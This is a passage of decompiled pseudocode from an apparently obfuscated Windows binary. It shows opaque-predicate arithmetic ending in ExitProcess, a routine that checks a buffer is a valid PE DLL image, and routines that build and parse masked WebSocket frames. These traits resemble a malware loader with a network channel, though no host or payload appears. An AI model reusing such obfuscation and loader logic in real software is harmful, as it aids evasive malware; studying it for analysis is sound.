  uVar23 = DAT_1400c3820 + uVar34 + 0x6acddedc + (uVar34 ^ uVar34 + 0x6acddedc) * 0x6acddedd;
  uVar20 = (ulonglong)local_44 * 0x23;
  uVar39 = ((ulonglong)&local_49 & 0xffffffff) * 0x36;
  uVar38 = (ulonglong)DAT_1400c3820 * 0x11;
  uVar35 = uVar20 + uVar39 + uVar38;
  auVar1._8_8_ = 0;
  auVar1._0_8_ = uVar35;
  uVar21 = uVar20 % 0x1fd + uVar39 % 0x1fd + uVar38 % 0x1fd;
  auVar2._8_8_ = 0;
  auVar2._0_8_ = uVar21;
  bVar42 = uVar35 % 0xfb == (uVar20 % 0xfb + uVar39 % 0xfb + uVar38 % 0xfb) % 0xfb &&
           (((int)uVar35 + SUB164(auVar1 * ZEXT816(0x80c121b28bd1bb),8) * -0x1fd ^
            (int)uVar21 + SUB164(auVar2 * ZEXT816(0x80c121b28bd1bb),8) * -0x1fd) & 0xffffU) == 0;
  uVar34 = local_44 ^ 0xcf9c96b2;
  uVar31 = local_44 ^ 0xcf9c96b2;
  if (((local_44 ^ uVar40 ^ 0x3377) * 0x15d90a1b >> 0xd & 1) == 0) {
    bVar42 = bVar42 && uVar34 + 0xce6a3901 + (uVar34 ^ uVar34 + 0xce6a3901) * -0x3195c6ff ==
                       uVar31 + 0xce6a3901 + (uVar31 ^ uVar31 + 0xce6a3901) * -0x3195c6ff;
  }
  uVar34 = local_44 + 0xa5a2b249 ^ 0x9a5b134c;
  uVar31 = local_44 + 0xa5a2b249 ^ 0x9a5b134c;
  DAT_1400c3820 = uVar23;
  if (!(bool)((bVar42 | (uVar34 * -0x32f7d800 | uVar34 * 0x3ff9a105 >> 0x15) ==
                        (uVar31 * -0x32f7d800 | uVar31 * 0x3ff9a105 >> 0x15) + 1) &
             (bVar42 | ((local_44 ^ 0xc766a7f8) * 0x76b01280 ^
                       (local_44 ^ 0xc766a7f8) * -0x63129fdb >> 0xd) ==
                       ((local_44 ^ 0xc766a7f8) * 0x76b01280 ^
                       (local_44 ^ 0xc766a7f8) * -0x63129fdb >> 0xd)))) {
    *(undefined8 *)(puVar29 + -8) = 0x140013cb8;
    lVar14 = FUN_1400a69b0();
    lVar14 = -lVar14;
    puVar13 = (uint *)(puVar29 + lVar14);
    *(undefined8 *)(puVar29 + lVar14 + -8) = 0x140013cc8;
    lVar15 = FUN_1400a69b0();
    lVar15 = -lVar15;
    pdVar27 = (double *)(puVar29 + lVar15 + lVar14);
    *(undefined8 *)(puVar29 + lVar15 + lVar14 + -8) = 0x140013cd8;
    lVar16 = FUN_1400a69b0();
    lVar16 = -lVar16;
    *puVar13 = 0x3d887530;
    uVar34 = (*puVar13 ^ 0x6af6ba24) * -0x61c8864f;
    uVar34 = uVar34 ^ uVar34 >> 7;
    *pdVar27 = (double)(int)uVar34;
    *puVar13 = (uint)(longlong)*pdVar27;
    puVar29[lVar16 + lVar15 + lVar14] = 4;
    puVar29[lVar16 + lVar15 + lVar14 + 1] = 0x7a;
    puVar29[lVar16 + lVar15 + lVar14 + 2] = 0x2b;
    puVar29[lVar16 + lVar15 + lVar14 + 3] = 0x3c;
    uVar36 = CONCAT44(uVar34,uVar34);
    *(undefined8 *)(puVar29 + lVar16 + lVar15 + lVar14 + -8) = 0x140013d32;
    lVar17 = FUN_1400a69b0();
    puVar28 = puVar29 + -lVar17 + lVar16 + lVar15 + lVar14;
    *(undefined8 *)(puVar29 + -lVar17 + lVar16 + lVar15 + lVar14) = uVar36;
  }
  local_110[0] = (int)local_110 + 0x5e600a6f;
                    /* WARNING: Subroutine does not return */
  *(undefined8 *)(puVar28 + -0x28) = 0x140013d59;
  ExitProcess(0);
}

/* ---- FUN_140016660 @ 0x140016660 ---- */
undefined8 FUN_140016660(ulonglong param_1,uint *param_2)

{
  ulonglong uVar1;
  undefined1 local_15;
  uint local_14;
  
  local_14 = 0;
  do {
    uVar1 = (ulonglong)local_14;
    if (*param_2 <= local_14) {
      local_15 = 0;
LAB_1400166b3:
      return CONCAT71((int7)(uVar1 >> 8),local_15);
    }
    uVar1 = *(ulonglong *)(param_2 + (ulonglong)local_14 * 2 + 2);
    if (uVar1 == param_1) {
      local_15 = 1;
      goto LAB_1400166b3;
    }
    local_14 = local_14 + 1;
  } while( true );
}

/* ---- FUN_1400166c0 @ 0x1400166c0 ---- */
undefined4 FUN_1400166c0(short *param_1,uint param_2)

{
  int *piVar1;
  undefined4 local_20;
  
  if ((param_1 == (short *)0x0) || (param_2 < 0x40)) {
    local_20 = 0;
  }
  else if (*param_1 == 0x5a4d) {
    if ((*(int *)(param_1 + 0x1e) < 1) ||
       ((ulonglong)param_2 - 0x108 < (ulonglong)*(uint *)(param_1 + 0x1e))) {
      local_20 = 0;
    }
    else {
      piVar1 = (int *)((longlong)param_1 + (longlong)*(int *)(param_1 + 0x1e));
      if (*piVar1 == 0x4550) {
        if ((int *)((longlong)param_1 + (ulonglong)param_2) < piVar1 + 0x42) {
          local_20 = 0;
        }
        else if ((*(ushort *)((longlong)piVar1 + 0x16) & 0x2000) == 0) {
          local_20 = 0;
        }
        else if (param_2 * 2 < (uint)piVar1[0x14]) {
          local_20 = 0;
        }
        else {
          local_20 = 1;
        }
      }
      else {
        local_20 = 0;
      }
    }
  }
  else {
    local_20 = 0;
  }
  return local_20;
}

/* ---- FUN_1400167e0 @ 0x1400167e0 ---- */
void FUN_1400167e0(undefined8 param_1,longlong param_2)

{
  DWORD DVar1;
  uint uVar2;
  int local_834;
  int local_830;
  int local_828;
  byte local_824 [4];
  int local_820;
  int local_81c;
  longlong local_818;
  undefined8 local_810;
  byte local_808 [2056];
  
  for (local_830 = 0; *(char *)(param_2 + local_830) != '\0'; local_830 = local_830 + 1) {
  }
  local_808[0] = 0x82;
  if (local_830 < 0x7e) {
    local_808[1] = (byte)local_830 | 0x80;
    local_834 = 2;
  }
  else if (local_830 < 0x10000) {
    local_808[1] = 0xfe;
    local_808[2] = (byte)((uint)local_830 >> 8);
    local_834 = 4;
    local_808[3] = (byte)local_830;
  }
  else {
    local_808[1] = 0xff;
    local_834 = 2;
    for (local_81c = 7; -1 < local_81c; local_81c = local_81c + -1) {
      local_808[local_834] = (byte)(local_830 >> ((byte)(local_81c << 3) & 0x1f));
      local_834 = local_834 + 1;
    }
  }
  local_818 = param_2;
  local_810 = param_1;
  DVar1 = GetTickCount();
  uVar2 = (uint)local_818 ^ DVar1;
  local_824[0] = (byte)uVar2;
  local_824[1] = (char)(uVar2 >> 8);
  local_824[2] = (char)(uVar2 >> 0x10);
  local_824[3] = (char)(uVar2 >> 0x18);
  for (local_820 = 0; local_820 < 4; local_820 = local_820 + 1) {
    local_808[local_834] = local_824[local_820];
    local_834 = local_834 + 1;
  }
  for (local_828 = 0; local_828 < local_830; local_828 = local_828 + 1) {
    local_808[local_834] = *(byte *)(local_818 + local_828) ^ local_824[local_828 % 4];
    local_834 = local_834 + 1;
  }
  (*DAT_1400c3828)(local_810,local_808,local_834,0);
  return;
}

/* ---- FUN_140016a20 @ 0x140016a20 ---- */
int FUN_140016a20(byte *param_1,int param_2,longlong param_3,int param_4)

{
  byte bVar1;
  byte local_53;
  int local_50;
  int local_48;
  byte local_44 [4];
  byte *local_40;
  int local_34;
  int local_30;
  byte local_29;
  ulonglong local_28;
  ulonglong local_20;
  ulonglong local_18;
  int local_c;
  longlong local_8;
  
  if ((((param_1 == (byte *)0x0) || (param_3 == 0)) || (param_2 < 2)) || (param_4 < 1)) {
    local_48 = 0;
  }
  else {
    local_29 = *param_1 & 0xf;
    bVar1 = param_1[1] & 0x80;
    local_50 = 2;
    local_18 = (ulonglong)(param_1[1] & 0x7f);
    if (local_18 == 0x7e) {
      if (param_2 < 4) {
        return 0;
      }
      local_18 = (ulonglong)CONCAT11(param_1[2],param_1[3]);
      local_50 = 4;
    }
    else if (local_18 == 0x7f) {
      return 0;
    }
    local_40 = param_1;
    local_30 = param_2;
    local_c = param_4;
    local_8 = param_3;
    FUN_140002420(local_44,0,4);
    if (bVar1 != 0) {
      if (local_30 < local_50 + 4) {
        return 0;
      }
      local_44[0] = local_40[local_50];
      local_44[1] = local_40[local_50 + 1];
      local_44[2] = local_40[local_50 + 2];
      local_44[3] = local_40[local_50 + 3];
      local_50 = local_50 + 4;
    }
    if ((ulonglong)(longlong)local_30 < (longlong)local_50 + local_18) {
      local_48 = 0;
    }
    else {
      local_34 = local_c + -1;
      if (local_c + -1 < 0) {
        local_34 = 0;
      }
      local_20 = local_18;
      if ((ulonglong)(longlong)local_34 < local_18) {
        local_20 = (longlong)local_34;
      }
      for (local_28 = 0; local_28 < local_20; local_28 = local_28 + 1) {
        local_53 = local_40[local_50 + (int)local_28];
        if (bVar1 != 0) {
          local_53 = local_53 ^ local_44[local_28 & 3];
        }
        *(byte *)(local_8 + (int)local_28) = local_53;
      }
      local_48 = (int)local_20;
      *(undefined1 *)(local_8 + local_48) = 0;
    }
  }
  return local_48;
}

